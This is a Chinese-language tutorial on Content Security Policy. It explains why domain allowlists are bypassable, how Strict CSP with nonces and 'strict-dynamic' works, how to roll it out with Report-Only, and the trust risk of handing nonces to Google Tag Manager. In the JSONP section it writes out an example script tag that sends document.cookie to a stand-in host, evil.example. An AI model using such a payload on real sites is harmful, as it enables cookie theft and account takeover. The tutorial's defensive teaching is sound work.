---
title: "Content Security Policy：為什麼網域白名單會失效，以及 Strict CSP 如何運作"
---

**你會學到：** `Content-Security-Policy` 標頭在瀏覽器裡究竟強制執行了什麼、攻擊者怎麼用 JSONP 與公開 CDN gadget 繞過傳統網域白名單、構成 Strict CSP 的四條核心指令、怎麼用 `Report-Only` 模式安全上線不炸掉正式環境，以及為什麼把 nonce 交給 Google Tag Manager 會讓整份政策形同虛設。

**CSP（Content Security Policy，內容安全政策）** 是伺服器送給瀏覽器的 HTTP 回應標頭，用來明確規範*這個頁面允許載入與執行哪些腳本、樣式、圖片與網路連線*。它最有價值的角色是當成防禦 [XSS](/blog/xss-from-first-principles) 的第二階段即時防線：就算某個跳脫漏洞溜進正式環境、讓攻擊者成功把 `<script>` 塞進 HTML，只要違反 CSP，瀏覽器就會直接拒絕執行。

## 為什麼網域白名單會失效（兩個真實繞過手法）

過去十年，教科書寫的 CSP 都是把信任的網域列在 `script-src` 裡：

```http
Content-Security-Policy: script-src 'self' https://cdn.jsdelivr.net https://apis.google.com
```

這個做法背後藏著一個危險假設：*這些網域上的每一個網址都絕對安全*。Google 資安團隊研究過大量真實網站的 CSP，發現**超過 94% 的網域白名單都能被輕易繞過**，最常見的手法有兩種：

### 繞過手法 1：利用白名單網域上的 JSONP endpoint
許多大型網域上仍留著舊式 JSONP 介面，會把網址上的 `?callback=` 參數原封不動輸出成可執行的 JavaScript。攻擊者只要在你的頁面上找到 HTML 注入點，根本不需要寫 inline script，直接塞一個指向你自家白名單網域的 `<script src="...">` 就能執行任意 JS：

```html
<!-- 完全符合 script-src https://apis.google.com，卻照樣跑起攻擊者的 JS！ -->
<script src="https://apis.google.com/complete/search?client=chrome&q=x&callback=fetch('https://evil.example/steal?c='+document.cookie)//"></script>
```

### 繞過手法 2：從公開 CDN 載入舊版套件 gadget
一旦白名單放行 `https://cdn.jsdelivr.net` 或 `https://unpkg.com`，就等於放行上面**曾經發布過的每一個套件版本**——包含舊版 AngularJS 1.x（會在 HTML 屬性裡解析並執行運算式）。攻擊者從你的白名單 CDN 載入舊版框架，不用任何 inline `<script>` 就能把任意 JS 跑起來。

網域白名單在**非腳本指令**（`img-src`、`font-src`、`connect-src`、`frame-src`、`form-action`）上依然很有用，因為它們限制了圖片載入來源與資料外傳目的地。但在 `script-src` 上，OWASP 與 Google 一致建議改用 **Strict CSP**。

## 什麼才叫真正的「Strict CSP」

**Strict CSP** 不再問*「哪些網域可以跑 JavaScript？」*，而是改問*「我的應用程式明確授權了哪幾個 `<script>` 標籤？」* 它把 `script-src` 裡的網域白名單換成密碼學憑證——**每次請求隨機產生的 nonce**（SSR）或 **SHA-256 內容雜湊值**（SSG）——再搭配 `'strict-dynamic'`：

```http
Content-Security-Policy:
  default-src 'self';
  script-src 'nonce-R9k2xP7q==' 'strict-dynamic';
  style-src 'self' 'unsafe-inline';
  img-src 'self' blob: data:;
  font-src 'self';
  connect-src 'self';
  object-src 'none';
  base-uri 'self';
  form-action 'self';
  frame-ancestors 'none';
```

真正扛起防禦的是這四條規則：

1. **`script-src` 使用 nonce 或 hash：** 只有帶著相符隨機 nonce（或相符 SHA-256 內容雜湊）的 `<script>` 才能執行。行內事件處理器（`<img onerror="...">`、`onclick="..."`）與 `javascript:` 網址會被瀏覽器直接擋掉。
2. **`'strict-dynamic'`：** 告訴現代瀏覽器忽略網域白名單，並信任由「已授權腳本」動態建立（`document.createElement('script')`）的子腳本。這讓 React／Next.js 的 code splitting 與 lazy chunk 正常運作，完全不用維護一大串 CDN 白名單。*（註：有時會看到 nonce 後面多寫 `'unsafe-inline' https:`，那只是為了相容極舊瀏覽器的退路——現代瀏覽器只要看到 nonce 或 hash 就會自動忽略那兩項。）*
3. **`object-src 'none'` 與 `base-uri 'self'`：** `object-src 'none'` 封掉會繞過腳本檢查的舊式外掛（`<object>`、`<embed>`）。`base-uri 'self'` 則防禦經典的 **base-tag 劫持**——如果攻擊者注入 `<base href="https://evil.example/">`，你原本合法的 `<script nonce="..." src="/_next/static/main.js">` 就會被導去攻擊者的伺服器下載惡意 JS！
4. **`frame-ancestors 'none'`：** 禁止其他網站把你的頁面塞進透明 `<iframe>` 裡，防禦誘騙使用者誤點隱藏按鈕的 **clickjacking（點擊劫持）**。

*（進階加分：高敏感度應用還可加上 `require-trusted-types-for 'script'`，強制 `innerHTML` 這類 DOM sink 只接受經過淨化的 Trusted Types 物件，直接從瀏覽器 API 層封死 DOM-based XSS。）*

## 第三方 Tag Manager（GTM）的遞移信任陷阱

`'strict-dynamic'` 會傳遞信任：你把 nonce 貼給某支腳本，那支腳本動態載入的一切都會跟著被信任。這在面對 Google Tag Manager（GTM）這類用戶端腳本管理器時會造成嚴重權衡。

只要你把伺服器的 nonce 給了 GTM，GTM 後台裡任何一個設錯的行銷 tag 或被盜的權限帳號，都能直接把任意 JavaScript 注入每一個已登入使用者的分頁——整套 Strict CSP 等於瞬間歸零。在需要登入的 SaaS 應用裡，建議把 GTM 排除在登入後路由之外，改用**第一方伺服器端遙測或 edge 轉送**，避免在瀏覽器裡放進不受限的外部腳本載入器。

## 如何安全上線 Strict CSP，不炸掉正式環境

在既有網站上直接開強制阻擋模式，很容易把某個第三方元件或啟動腳本擋掉。業界標準的兩階段上線流程是：

1. **先開 `Report-Only` 模式：** 把完全相同的規則放在 `Content-Security-Policy-Report-Only` 標頭並接上 `report-to` 端點。瀏覽器會回報所有違規，但不會阻擋任何真實使用者。
2. **清掉雜訊後再切強制模式：** 等真實流量連續幾天在所有路由都沒有非預期違規後，再把標頭名稱改成 `Content-Security-Policy`（強制執行），並保留 `report-to`，讓未來的 XSS 嘗試立刻浮現在第三階段監控告警裡。

## 在 CI 裡驗證 Strict CSP

- **瀏覽器 e2e 測試（Playwright）：** 走過所有關鍵路由（公開頁與登入頁），斷言瀏覽器 console 出現零筆 `securitypolicyviolation` 事件，並確認每個 `<script>` 都帶有對應的 nonce（SSR）或合法 hash（SSG）。
- **被動 DAST（OWASP ZAP）：** 驗證每個 HTML 回應都包含 `Content-Security-Policy`、`frame-ancestors 'none'` 與 `object-src 'none'`，且 `script-src` 裡絕不混入 `'unsafe-eval'` 或裸奔的 `'unsafe-inline'`。

> [!PRINCIPLE] 核心原則
> 不要問「哪些網域能跑 JavaScript？」改問「我的應用程式明確授權了哪幾個 `<script>` 標籤？」用 nonce 或 hash 搭配 `'strict-dynamic'`，鎖死 `base-uri` 與 `object-src`，先以 `Report-Only` 安全上線，並絕不把遞移信任交給不受限的第三方 tag 載入器。
